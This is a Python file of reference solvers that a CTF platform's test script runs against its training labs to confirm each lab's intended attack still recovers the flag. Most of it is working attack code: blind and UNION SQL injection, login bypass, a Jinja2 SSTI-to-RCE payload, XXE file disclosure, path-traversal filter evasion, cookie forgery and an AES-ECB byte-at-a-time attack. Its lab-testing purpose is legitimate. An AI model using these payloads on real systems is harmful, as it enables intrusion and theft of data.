"""Reference solvers for the labs fixed in Phase 7 and for the labs that had no exploit probe
(standard library only).

Each solver runs the intended attack against a lab and prints what it recovered (the flag).
Used by exploit-probes.sh, which runs this file in a throw-away python container that shares the
network namespace of the VPN client container, so it reaches the lab the way a player does:

  docker run -i --rm --network container:<vpn-client> python:3.11-slim-bookworm \
      python - <slug> <lab-ip> < scripts/infra-tests/lab-solvers.py

Exit status 0 when the solver ran to the end, 1 when it failed (message on stderr). The caller
decides whether the printed flag is right (it hashes it against the instance's flag_hash).
"""
import base64
import codecs
import http.client
import json
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"CTF\{[^}\s]{1,120}\}")
TIMEOUT = 15


def get(ip, path):
    with urllib.request.urlopen(f"http://{ip}{path}", timeout=TIMEOUT) as r:
        return r.read()


def post(ip, path, fields, headers=None):
    """POST a form without following redirects; returns (status, headers, body)."""
    body = urllib.parse.urlencode(fields)
    conn = http.client.HTTPConnection(ip, 80, timeout=TIMEOUT)
    h = {"Content-Type": "application/x-www-form-urlencoded"}
    h.update(headers or {})
    conn.request("POST", path, body, h)
    r = conn.getresponse()
    out = (r.status, dict(r.getheaders()), r.read())
    conn.close()
    return out


def blind_extract(oracle, expr, max_len=200):
    """Recover the text value of SQL expression `expr` with a boolean oracle(condition) -> bool.
    Binary search on each character's code point (printable ASCII)."""
    lo, hi = 0, max_len
    while lo < hi:  # length
        mid = (lo + hi + 1) // 2
        if oracle(f"length(({expr}))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    n, out = lo, ""
    for i in range(1, n + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if oracle(f"unicode(substr(({expr}),{i},1))>={mid}"):
                lo = mid
            else:
                hi = mid - 1
        out += chr(lo)
    return out


# --- SQL injection labs -------------------------------------------------------------------------

def blind_sqli_1(ip):
    def oracle(cond):
        st, _, _ = post(ip, "/", {"username": f"admin' AND {cond}--", "password": "x"})
        return st == 200
    print(blind_extract(oracle, "SELECT password FROM users WHERE username='admin'"))


def blind_sqli_dark_side(ip):
    def oracle(cond):
        _, _, body = post(ip, "/", {"username": f"nobody' OR {cond}--", "password": "x"})
        return b"Welcome back" in body
    # Enumerate the schema first: the flag is in a table whose name is not given.
    tables = blind_extract(oracle, "SELECT group_concat(name) FROM sqlite_master WHERE type='table'")
    other = [t for t in tables.split(",") if t and t != "users"]
    if not other:
        raise RuntimeError(f"no table besides users: {tables!r}")
    cols = blind_extract(oracle, f"SELECT group_concat(name) FROM pragma_table_info('{other[0]}')")
    expr = "SELECT group_concat(" + "||' '||".join(cols.split(",")) + f") FROM {other[0]}"
    print(blind_extract(oracle, expr, max_len=400))


def sql_injection(ip):
    _, _, body = post(ip, "/login", {"username": "admin'--", "password": "x"})
    print(body.decode("utf-8", "replace"))


def sqli_lab(ip):
    payload = "x' UNION SELECT password FROM users WHERE username='admin'--"
    _, _, body = post(ip, "/", {"username": payload, "password": "x"})
    print(body.decode("utf-8", "replace"))


def hackers_haven_sqli(ip):
    st, headers, _ = post(ip, "/login", {"username": "admin'--", "password": "x"})
    cookie = next((v for k, v in headers.items() if k.lower() == "set-cookie"), "")
    if st != 302 or not cookie:
        raise RuntimeError(f"login bypass failed (status {st})")
    conn = http.client.HTTPConnection(ip, 80, timeout=TIMEOUT)
    conn.request("GET", "/admin", headers={"Cookie": cookie.split(";")[0]})
    print(conn.getresponse().read().decode("utf-8", "replace"))


# --- Crypto labs --------------------------------------------------------------------------------

def caesar(text, shift):
    out = []
    for ch in text:
        if "a" <= ch <= "z":
            out.append(chr((ord(ch) - 97 + shift) % 26 + 97))
        elif "A" <= ch <= "Z":
            out.append(chr((ord(ch) - 65 + shift) % 26 + 65))
        else:
            out.append(ch)
    return "".join(out)


def crypto_starter(ip):
    page = get(ip, "/").decode()
    m = re.search(r"Encrypted message:\s*<code>([^<]+)</code>", page)
    print(codecs.decode(m.group(1), "rot13"))


def caesars_cipher(ip):
    page = get(ip, "/").decode()
    secret = re.search(r"Encrypted flag:\s*<code>([^<]+)</code>", page).group(1)
    # Chosen plaintext: encrypt "a" and read the shift.
    _, _, body = post(ip, "/", {"message": "a"})
    enc = re.search(r"Encrypted message:\s*<code>([^<]+)</code>", body.decode()).group(1)
    shift = (ord(enc[0]) - ord("a")) % 26
    print(caesar(secret, -shift))


def broken_aes(ip):
    """AES-ECB byte-at-a-time: the service returns ECB(key, input || secret)."""
    def enc(data):
        _, _, body = post(ip, "/encrypt", {"data": data.hex()})
        return base64.b64decode(body.strip())

    bs = 16
    cands = [bytes([c]) for c in range(32, 127)]
    known = b""
    while not known.endswith(b"}") and len(known) < 200:
        pad = b"A" * (bs - 1 - (len(known) % bs))
        prefix = (pad + known)[-(bs - 1):]
        # One request: every candidate block first (block-aligned), then the alignment padding.
        ct = enc(b"".join(prefix + c for c in cands) + pad)
        blocks = [ct[i:i + bs] for i in range(0, len(ct), bs)]
        target = blocks[len(cands) + len(known) // bs]
        hit = [c for i, c in enumerate(cands) if blocks[i] == target]
        if not hit:
            raise RuntimeError(f"no candidate matched after {known!r}")
        known += hit[0]
    print(known.decode())


# --- Forensics labs -----------------------------------------------------------------------------

def digital_footprint(ip):
    pdf = get(ip, "/document.pdf").decode("latin-1")
    info = re.search(r"/Subject\s*<([0-9A-Fa-f]+)>", pdf)
    print(bytes.fromhex(info.group(1)).decode())


def forensic_file_analysis(ip):
    log = get(ip, "/log.txt").decode()
    for line in log.splitlines():
        m = re.search(r"PGS\{[^}]+\}", line)
        if m:
            print(codecs.decode(m.group(0), "rot13"))
            return
    raise RuntimeError("no ROT13 flag in log.txt")


def test_dup_a(ip):
    log = get(ip, "/log").decode()
    print("\n".join(l for l in log.splitlines() if "CTF{" in l))


def test_dup_b(ip):
    log = get(ip, "/logs/access.log").decode()
    chunks = {}
    for m in re.finditer(r"GET /static/pixel\.gif\?seq=(\d+)&d=([0-9a-f]+) ", log):
        chunks[int(m.group(1))] = m.group(2)
    print(bytes.fromhex("".join(chunks[k] for k in sorted(chunks))).decode())


# --- Uploaded (reviewed) lab fixed in Phase 7 ---------------------------------------------------

def reviewed_ssti(ip):
    """Jinja2 SSTI to RCE (CyberReport Studio and its uploaded variants share /preview)."""
    payload = "{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}"
    _, _, body = post(ip, "/preview", {"analyst": "a", "title": "t", "template": payload})
    print(body.decode("utf-8", "replace"))


# --- Labs that worked at baseline but had no exploit probe (added after Phase 7) ----------------

def endpoint_enumeration(ip):
    """Recon as a player does: follow the paths leaked by robots.txt, sitemap.xml and HTML
    comments/links (breadth-first, same host only) until a page returns the flag."""
    seen, queue = set(), ["/", "/robots.txt", "/sitemap.xml"]
    path_re = re.compile(r"(?:Disallow:\s*|Allow:\s*|href=[\"']|<loc>(?:https?://[^/<]+)?|<!--[^>]*?)(/[A-Za-z0-9_./-]*)")
    while queue and len(seen) < 60:
        path = queue.pop(0)
        if path in seen:
            continue
        seen.add(path)
        try:
            body = get(ip, path).decode("utf-8", "replace")
        except Exception:  # noqa: BLE001 - 404s and the like are part of recon
            continue
        if FLAG_RE.search(body):
            print(f"found at {path}: {body}")
            return
        found = [p.rstrip(".") for p in path_re.findall(body)]
        # An API index lists its endpoints relative to itself ({"endpoints": ["/debug", ...]}).
        try:
            found += [path.rstrip("/") + ep for ep in json.loads(body).get("endpoints", [])]
        except (ValueError, AttributeError):
            pass
        queue += [p for p in found if p not in seen]
    raise RuntimeError(f"flag not found after {len(seen)} paths: {sorted(seen)}")


def security_headers_audit(ip):
    # The role lives in a client-side cookie without integrity: log in as guest, then forge it.
    _, headers, _ = post(ip, "/login", {})
    cookie = next((v for k, v in headers.items() if k.lower() == "set-cookie"), "")
    if "role=guest" not in cookie:
        raise RuntimeError(f"no guest role cookie: {cookie!r}")
    conn = http.client.HTTPConnection(ip, 80, timeout=TIMEOUT)
    conn.request("GET", "/admin", headers={"Cookie": "role=admin"})
    print(conn.getresponse().read().decode("utf-8", "replace"))


def xxe_file_disclosure(ip):
    xml = ('<?xml version="1.0"?><!DOCTYPE f [<!ENTITY x SYSTEM "file:///flag.txt">]>'
           "<factura><cliente>&x;</cliente></factura>")
    conn = http.client.HTTPConnection(ip, 80, timeout=TIMEOUT)
    conn.request("POST", "/import", xml, {"Content-Type": "application/xml"})
    print(conn.getresponse().read().decode("utf-8", "replace"))


def portal_aurelia(ip):
    # The filter removes "../" once (not recursively): "....//" becomes "../".
    print(get(ip, "/ver?doc=....//....//flag.txt").decode("utf-8", "replace"))


SOLVERS = {
    "endpoint-enumeration": endpoint_enumeration,
    "security-headers-audit": security_headers_audit,
    "xxe-file-disclosure": xxe_file_disclosure,
    "ssti-template-vault": reviewed_ssti,
    "reviewed-agua-cyberreport-studio-ssti-bf4f0ab4": reviewed_ssti,
    "reviewed-cyberreport-studio-de14f621": reviewed_ssti,
    "reviewed-portal-de-documentos-aurelia-85827ecf": portal_aurelia,
    "reviewed-web-server-side-template-injection-4f07742e": reviewed_ssti,
    "blind-sqli-1": blind_sqli_1,
    "blind-sqli-dark-side": blind_sqli_dark_side,
    "sql-injection": sql_injection,
    "sqli-lab": sqli_lab,
    "hackers-haven-sqli": hackers_haven_sqli,
    "crypto-starter": crypto_starter,
    "caesars-cipher": caesars_cipher,
    "broken-aes": broken_aes,
    "digital-footprint": digital_footprint,
    "forensic-file-analysis": forensic_file_analysis,
    "test-dup-a": test_dup_a,
    "test-dup-b": test_dup_b,
}

if __name__ == "__main__":
    slug, ip = sys.argv[1], sys.argv[2]
    try:
        SOLVERS[slug](ip)
    except Exception as e:  # noqa: BLE001 - report any failure to the caller
        print(f"solver {slug}: {type(e).__name__}: {e}", file=sys.stderr)
        sys.exit(1)
